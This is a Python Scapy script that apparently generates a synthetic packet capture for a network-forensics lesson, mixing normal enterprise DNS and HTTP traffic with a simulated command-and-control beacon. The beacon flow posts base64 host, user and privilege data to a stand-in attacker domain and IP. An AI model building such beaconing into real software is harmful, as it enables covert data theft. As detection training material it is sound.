#!/usr/bin/env python3
"""
Lesson 1 Lab PCAP Generator — Threat Hunting & Network Forensics with Wireshark
Emmanuel Corels Academy

Generates lesson01_encapsulation_soc.pcap containing:
  1. Normal enterprise DNS + TCP 3-way handshake + HTTP GET /dashboard (10.10.20.15 -> 10.10.50.10)
  2. Suspicious C2-style DNS + TCP + HTTP POST /api/v1/checkin beacon (10.10.20.15 -> 198.51.100.77:8080)
All IPs and payloads are synthetic RFC 1918 / RFC 5737 documentation ranges for safe lab study.
"""
from scapy.all import Ether, IP, UDP, TCP, DNS, DNSQR, DNSRR, Raw, wrpcap
import base64

WORKSTATION_MAC = "00:1a:2b:3c:4d:15"
GATEWAY_MAC = "00:1a:2b:3c:4d:01"
SERVER_MAC = "00:1a:2b:3c:4d:50"

WS_IP = "10.10.20.15"
DNS_IP = "10.10.10.53"
PORTAL_IP = "10.10.50.10"
C2_IP = "198.51.100.77"  # RFC 5737 TEST-NET-2 documentation IP

packets = []
t = 1766200000.000000

def add(pkt, dt=0.012):
    global t
    t += dt
    pkt.time = t
    packets.append(pkt)

# --- Flow 1: Normal DNS lookup for portal.ecacademy.local ---
add(
    Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC)
    / IP(src=WS_IP, dst=DNS_IP, ttl=64)
    / UDP(sport=51420, dport=53)
    / DNS(id=0x1a2b, rd=1, qd=DNSQR(qname="portal.ecacademy.local")),
    dt=0.0
)
add(
    Ether(src=GATEWAY_MAC, dst=WORKSTATION_MAC)
    / IP(src=DNS_IP, dst=WS_IP, ttl=64)
    / UDP(sport=53, dport=51420)
    / DNS(
        id=0x1a2b, qr=1, aa=1, rd=1, ra=1,
        qd=DNSQR(qname="portal.ecacademy.local"),
        an=DNSRR(rrname="portal.ecacademy.local", ttl=300, rdata=PORTAL_IP)
    ),
    dt=0.008
)

# --- Flow 2: Normal Enterprise HTTP GET /dashboard ---
c_seq, s_seq = 1000, 5000
sport = 52310

add(Ether(src=WORKSTATION_MAC, dst=SERVER_MAC) / IP(src=WS_IP, dst=PORTAL_IP, ttl=64) / TCP(sport=sport, dport=80, flags="S", seq=c_seq), dt=0.015)
add(Ether(src=SERVER_MAC, dst=WORKSTATION_MAC) / IP(src=PORTAL_IP, dst=WS_IP, ttl=64) / TCP(sport=80, dport=sport, flags="SA", seq=s_seq, ack=c_seq + 1), dt=0.004)
c_seq += 1
s_seq += 1
add(Ether(src=WORKSTATION_MAC, dst=SERVER_MAC) / IP(src=WS_IP, dst=PORTAL_IP, ttl=64) / TCP(sport=sport, dport=80, flags="A", seq=c_seq, ack=s_seq), dt=0.002)

http_get = (
    "GET /dashboard HTTP/1.1\r\n"
    "Host: portal.ecacademy.local\r\n"
    "User-Agent: Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0\r\n"
    "Accept: text/html\r\n"
    "Connection: close\r\n\r\n"
).encode()
add(Ether(src=WORKSTATION_MAC, dst=SERVER_MAC) / IP(src=WS_IP, dst=PORTAL_IP, ttl=64) / TCP(sport=sport, dport=80, flags="PA", seq=c_seq, ack=s_seq) / Raw(load=http_get), dt=0.005)
c_seq += len(http_get)

http_200 = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.26.2\r\n"
    "Content-Type: text/html\r\n"
    "Content-Length: 45\r\n\r\n"
    "<html><body>Welcome to EC Portal</body></html>"
).encode()
add(Ether(src=SERVER_MAC, dst=WORKSTATION_MAC) / IP(src=PORTAL_IP, dst=WS_IP, ttl=64) / TCP(sport=80, dport=sport, flags="PA", seq=s_seq, ack=c_seq) / Raw(load=http_200), dt=0.011)
s_seq += len(http_200)

add(Ether(src=WORKSTATION_MAC, dst=SERVER_MAC) / IP(src=WS_IP, dst=PORTAL_IP, ttl=64) / TCP(sport=sport, dport=80, flags="FA", seq=c_seq, ack=s_seq), dt=0.004)
add(Ether(src=SERVER_MAC, dst=WORKSTATION_MAC) / IP(src=PORTAL_IP, dst=WS_IP, ttl=64) / TCP(sport=80, dport=sport, flags="FA", seq=s_seq, ack=c_seq + 1), dt=0.003)
add(Ether(src=WORKSTATION_MAC, dst=SERVER_MAC) / IP(src=WS_IP, dst=PORTAL_IP, ttl=64) / TCP(sport=sport, dport=80, flags="A", seq=c_seq + 1, ack=s_seq + 1), dt=0.002)

# --- Flow 3: Suspicious DNS Lookup for external domain ---
add(
    Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC)
    / IP(src=WS_IP, dst=DNS_IP, ttl=64)
    / UDP(sport=54891, dport=53)
    / DNS(id=0x9f44, rd=1, qd=DNSQR(qname="cdn-metrics-sync.xyz")),
    dt=1.250
)
add(
    Ether(src=GATEWAY_MAC, dst=WORKSTATION_MAC)
    / IP(src=DNS_IP, dst=WS_IP, ttl=64)
    / UDP(sport=53, dport=54891)
    / DNS(
        id=0x9f44, qr=1, rd=1, ra=1,
        qd=DNSQR(qname="cdn-metrics-sync.xyz"),
        an=DNSRR(rrname="cdn-metrics-sync.xyz", ttl=60, rdata=C2_IP)
    ),
    dt=0.032
)

# --- Flow 4: Suspicious HTTP POST C2-Style Beacon on Port 8080 ---
c2_seq, s2_seq = 20000, 90000
sport2 = 53904

add(Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC) / IP(src=WS_IP, dst=C2_IP, ttl=64) / TCP(sport=sport2, dport=8080, flags="S", seq=c2_seq), dt=0.018)
add(Ether(src=GATEWAY_MAC, dst=WORKSTATION_MAC) / IP(src=C2_IP, dst=WS_IP, ttl=51) / TCP(sport=8080, dport=sport2, flags="SA", seq=s2_seq, ack=c2_seq + 1), dt=0.044)
c2_seq += 1
s2_seq += 1
add(Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC) / IP(src=WS_IP, dst=C2_IP, ttl=64) / TCP(sport=sport2, dport=8080, flags="A", seq=c2_seq, ack=s2_seq), dt=0.002)

beacon_body = base64.b64encode(b"host=WS04&user=jdoe&priv=admin").decode()
http_post = (
    f"POST /api/v1/checkin HTTP/1.1\r\n"
    f"Host: cdn-metrics-sync.xyz:8080\r\n"
    f"User-Agent: Mozilla/4.0 (compatible; BeaconAgent)\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(beacon_body) + 5}\r\n\r\n"
    f"data={beacon_body}"
).encode()
add(Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC) / IP(src=WS_IP, dst=C2_IP, ttl=64) / TCP(sport=sport2, dport=8080, flags="PA", seq=c2_seq, ack=s2_seq) / Raw(load=http_post), dt=0.006)
c2_seq += len(http_post)

http_c2_resp = (
    "HTTP/1.1 200 OK\r\n"
    "Server: CustomHTTP/1.0\r\n"
    "Content-Type: text/plain\r\n"
    "Content-Length: 14\r\n\r\n"
    "cmd=sleep:300\n"
).encode()
add(Ether(src=GATEWAY_MAC, dst=WORKSTATION_MAC) / IP(src=C2_IP, dst=WS_IP, ttl=51) / TCP(sport=8080, dport=sport2, flags="PA", seq=s2_seq, ack=c2_seq) / Raw(load=http_c2_resp), dt=0.048)
s2_seq += len(http_c2_resp)

add(Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC) / IP(src=WS_IP, dst=C2_IP, ttl=64) / TCP(sport=sport2, dport=8080, flags="FA", seq=c2_seq, ack=s2_seq), dt=0.005)
add(Ether(src=GATEWAY_MAC, dst=WORKSTATION_MAC) / IP(src=C2_IP, dst=WS_IP, ttl=51) / TCP(sport=8080, dport=sport2, flags="FA", seq=s2_seq, ack=c2_seq + 1), dt=0.041)
add(Ether(src=WORKSTATION_MAC, dst=GATEWAY_MAC) / IP(src=WS_IP, dst=C2_IP, ttl=64) / TCP(sport=sport2, dport=8080, flags="A", seq=c2_seq + 1, ack=s2_seq + 1), dt=0.002)

out_file = "lesson01_encapsulation_soc.pcap"
wrpcap(out_file, packets)
print(f"Generated {out_file} with {len(packets)} packets.")
